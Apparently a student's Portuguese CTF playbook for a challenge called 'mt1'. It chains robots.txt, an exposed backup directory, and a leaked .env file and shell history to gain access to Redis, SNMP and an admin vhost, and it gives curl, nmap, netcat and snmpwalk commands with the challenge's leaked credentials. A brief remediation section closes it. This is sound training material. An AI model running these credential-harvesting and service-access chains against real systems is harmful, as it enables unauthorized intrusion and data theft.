# mt1 — Dinastia Perimeter: robots → backup → `.env` + `.bash_history` → Redis / SNMP / admin vhost

> Playbook reconstruído a partir do write-up de um colega (que **não** chegou à flag) e do que se
> pode deduzir. Os passos até às credenciais estão confirmados; a parte final tem ramos
> (Redis / SNMP / vhost admin) por ordem de probabilidade — faz todos até aparecer a flag.

| | |
|---|---|
| Tipo | recon / infoleak → serviço de rede |
| Alvo | `http://mt1.chal.deti:8074` |
| CWEs dados | CWE-200, CWE-209, CWE-284, CWE-497, CWE-538, CWE-548 |
| Dificuldade | easy (6 solves) |
| Flag | não obtida pelo colega |

## TL;DR (para o exame)

`/robots.txt` → `Disallow: /backup/` → listagem → `site-backup-2026-11.tar.gz` → `.env`
(`REDIS_PASSWORD=d1nastia-r3dis`, `SNMP_RO_COMMUNITY=dinastia-ro`) + `.bash_history` (os comandos
exatos do admin). Repetir esses comandos: Redis com `AUTH` e ler as chaves `provisioning:*`
(**`GET provisioning:flag`**, numa porta do `nmap`: 8075/8076 são candidatas);
`snmpwalk` em `udp:dl-edge01:10161`; `admin.mt1.chal.deti`. A password é regenerada a cada arranque
→ **voltar a sacar o backup** se a instância reiniciar.

## Como reconhecer

- Só uma página "bonita" e nada para injetar → é um chall de **recon**: robots, listagens, backups.
- Os CWEs contam a história toda: 548 (directory listing) → 538 (ficheiro com segredos num sítio
  público) → 200/497 (informação do sistema exposta: credenciais, hostnames, portas) → 284 (controlo
  de acesso: um serviço que aceita quem tiver a password) → 209 (erros que mostram informação).
- Seis CWEs = vários passos encadeados. Um chall "easy" do exame ≈ 2–4 challs de treino seguidos.

## Como confirmar (é vulnerável?)

| Passo | Envia | Vês | Conclusão |
|---|---|---|---|
| robots | `curl -s $T/robots.txt` | `Disallow: /backup/`, `Disallow: /status`, `Sitemap: …` | caminhos escondidos → abrir todos |
| listagem | `curl -s $T/backup/` | `Index of /backup/` | CWE-548 confirmado |
| backup | `curl -sO $T/backup/site-backup-2026-11.tar.gz; file *.tar.gz` | `gzip compressed data` (647 bytes) | CWE-538 |
| Redis | `printf 'PING\r\n' \| nc -w 3 <host> 6379` | `-NOAUTH Authentication required.` | Redis existe e pede password → usar a do `.env` |
| Redis com password | `printf 'AUTH d1nastia-r3dis\r\nPING\r\n' \| nc -w 3 <host> 6379` | `+OK` `+PONG` | credenciais válidas → ler tudo |
| SNMP | `snmpwalk -v2c -c dinastia-ro udp:<host>:10161 .1.3.6.1.2.1.1` | `sysDescr…` | community válida |
| vhost | `curl -si -H 'Host: admin.mt1.chal.deti' $T/` vs `-H 'Host: zzz.mt1.chal.deti'` | tamanhos/títulos diferentes | vhost admin existe |

## Passo a passo

### Recon (≈ 5 min)
```bash
export T=http://mt1.chal.deti:8074
curl -s $T/robots.txt
curl -s $T/sitemap.xml                    # o Sitemap aponta para http://mt1.chal.deti/ sem porta: pedir na 8074
curl -si $T/status                        # ler TUDO: nomes de nós (dl-edge01), portas, versões (CWE-497)
curl -s $T/backup/                        # Index of /backup/
curl -sO $T/backup/site-backup-2026-11.tar.gz
mkdir loot && tar -xvzf site-backup-2026-11.tar.gz -C loot && ls -la loot     # dotfiles!
cat loot/.env loot/.bash_history
```
`.env` (resumo): `REDIS_PASSWORD=d1nastia-r3dis`, `SNMP_RO_COMMUNITY=dinastia-ro`,
`NOC_EMAIL=noc@dinastia-logistics.example`, `RELAY_CHANNEL=stable`, e o comentário *"rebuilt per
start so the password always matches the running redis"* = **as credenciais estão vivas**.

`.bash_history` = receita:
```
cd /opt/edge-tools
redis-cli -a d1nastia-r3dis --scan --pattern 'provisioning:*'     ← as chaves interessantes
redis-cli -a d1nastia-r3dis GET provisioning:last_sync
redis-cli -a d1nastia-r3dis SET provisioning:last_sync "2026-11-08T22:14Z"
./fleet-sync.sh --window 2026-11-16T02:00Z
curl http://admin.mt1.chal.deti/                                  ← vhost admin
snmpwalk -v2c -c dinastia-ro udp:dl-edge01:10161 .1.3.6.1.2.1.1   ← SNMP numa porta não-standard
```
O `redis-cli` não tem `-h` → o Redis está na mesma máquina que o site (ou num host que tens de
descobrir). Portas:
```bash
nmap -p- --min-rate 3000 mt1.chal.deti                 # 6379? outra porta? (o Redis pode estar exposto numa porta estranha)
sudo nmap -sU -p 161,10161 mt1.chal.deti               # SNMP
for h in dl-edge01 dl-edge01.mt1.chal.deti redis.mt1.chal.deti admin.mt1.chal.deti; do getent hosts $h; done
```

### Exploração — ramo A: Redis (o mais provável)
```bash
# sem redis-cli (foi aqui que o colega ficou preso): netcat com comandos inline, AUTH primeiro, esperar pela resposta
printf 'AUTH d1nastia-r3dis\r\nINFO keyspace\r\nKEYS provisioning:*\r\n' | nc -w 3 mt1.chal.deti 6379
# melhor: o script (lê cada chave com o comando certo para o TYPE, todas as DBs, grep da flag)
python scripts/network/redis_client.py mt1.chal.deti:6379 -a d1nastia-r3dis --info
python scripts/network/redis_client.py mt1.chal.deti:6379 -a d1nastia-r3dis --dump 'provisioning:*'
python scripts/network/redis_client.py mt1.chal.deti:6379 -a d1nastia-r3dis --dump
```
- `-WRONGTYPE` num `GET` = a chave é hash/lista → `TYPE k` e `HGETALL`/`LRANGE` (o script faz isto).
- `INFO keyspace` mostra `db0`, `db1`… → as chaves podem estar noutra DB (`SELECT n`).
- Os valores podem ser a flag ou credenciais/tokens para o vhost admin.
- Se o histórico faz `SET provisioning:last_sync` e há um `fleet-sync` com `--window`, a app
  provavelmente **lê** essa chave: vê se o `/status` ou o admin mostram o valor; se sim, mudar o
  valor (ex.: para dentro da janela `2026-11-16T02:00Z`) pode desbloquear algo (hipótese).

### Exploração — ramo B: SNMP
```bash
snmpwalk -v2c -c dinastia-ro udp:mt1.chal.deti:10161 .1.3.6.1.2.1.1     # o comando do histórico (host = o do chall se dl-edge01 não resolver)
snmpwalk -v2c -c dinastia-ro udp:mt1.chal.deti:10161 .1                 # depois a árvore TODA
python scripts/network/snmp_walk.py mt1.chal.deti:10161 -c dinastia-ro --oid 1.3.6.1 | grep -i -E 'flag|pass|key'
```
Procurar em `sysDescr/sysContact/sysLocation`, processos com argumentos
(`1.3.6.1.2.1.25.4.2.1.5`) e NET-SNMP-EXTEND (`1.3.6.1.4.1.8072.1.3`).

### Exploração — ramo C: vhost admin
```bash
curl -si http://admin.mt1.chal.deti:8074/
curl -si -H 'Host: admin.mt1.chal.deti' http://mt1.chal.deti:8074/
curl -si http://admin.mt1.chal.deti/                   # porta 80, como no histórico
```
No vhost repetir o recon (robots, `/status`, login) e tentar as credenciais/tokens do `.env` e do
Redis. Provocar erros (parâmetros errados) por causa do CWE-209.

## Payload / exploit final

```bash
curl -s $T/backup/site-backup-2026-11.tar.gz | tar -xzO .env          # password atual
python scripts/network/redis_client.py mt1.chal.deti:6379 -a "$(curl -s $T/backup/site-backup-2026-11.tar.gz | tar -xzO .env | sed -n 's/^REDIS_PASSWORD=//p')" --dump
```

## Porque funciona

O servidor web lista `/backup/` e o backup inclui o `.env` com os segredos do Redis/SNMP e o
histórico da shell do admin. O Redis (e o agente SNMP) estão acessíveis da rede e a única proteção
é essa password partilhada, por isso quem tiver o backup lê todos os dados.

## Correção

Desligar directory listing; nunca pôr `.env`/`.bash_history` em backups nem na raiz web; `robots.txt`
não é controlo de acesso; Redis/SNMP só em rede interna (bind/firewall), ACLs no Redis, SNMPv3;
segredos num gestor de segredos.

## Becos sem saída / notas

- O colega tinha a password mas perdeu o tempo todo a tentar falar com o Redis via `nc`:
  esqueceu o `\r\n`/`AUTH`/esperar pela resposta. Usar `printf … | nc -w 3` ou o script.
  **Lição: se uma ferramenta não colabora em 10 min, troca de ferramenta ou de chall.**
- `Timeout` no SNMP ≠ porta fechada (UDP): pode ser community, porta ou versão errada.
- A password muda a cada arranque da instância → se o `AUTH` falhar depois de um reset, sacar o
  backup outra vez.

## Segundo write-up (outro colega, também sem flag)

Log cru: [evidence/logs/mt1-perimeter.md](../evidence/logs/mt1-perimeter.md). Acrescenta:

- **IP e servidor**: `http://10.110.3.72:8074/`, `nginx/1.22.1`; `robots.txt` igual
  (`/backup/`, `/status`, `Sitemap: http://mt1.chal.deti/sitemap.xml`).
- Junto ao backup havia um **`redis instructions.txt`** que confirma o caminho: *"Redis speaks
  plain text, so nc is enough … host and port are the ones you found with your scan"*, `AUTH
  <password>` → `+OK`, `SCAN 0 MATCH <pattern>*` até o cursor voltar a `0`, e **`GET
  provisioning:flag`** (a chave da flag), com o one-liner
  `printf 'AUTH <password>\r\nSCAN 0\r\nQUIT\r\n' | nc -q1 <host> <port>`.
- O Redis **não** está na 6379 do mt1: as instruções mandam usar a porta "do teu scan". O colega
  lembra-se de ver **8075/8076** abertas (não ficou registado) → primeiro candidato:
  ```bash
  nmap -p 8070-8090 -sV 10.110.3.72
  for p in 8075 8076; do printf 'PING\r\n' | nc -w3 10.110.3.72 $p; done        # -NOAUTH = é o Redis
  printf 'AUTH d1nastia-r3dis\r\nGET provisioning:flag\r\nQUIT\r\n' | nc -q1 10.110.3.72 <porta>
  ```
- Ficou preso exatamente no mesmo sítio que o primeiro (sem host/porta → `nc` sem destino). Lição
  repetida por dois alunos: **fazer o `nmap -p-` logo no início** quando o chall fala de serviços.

## Notas relacionadas

- [robots-sitemap](../../../02-info-leak/robots-sitemap.md) · [directory-listing](../../../02-info-leak/directory-listing.md) · [backup-files](../../../02-info-leak/backup-files.md)
- [redis](../../../09-network/redis.md) · [snmp](../../../09-network/snmp.md) · [vhosts](../../../01-recon/vhosts.md)
- [is it vulnerable?](../../../00-start/10-is-it-vulnerable.md)
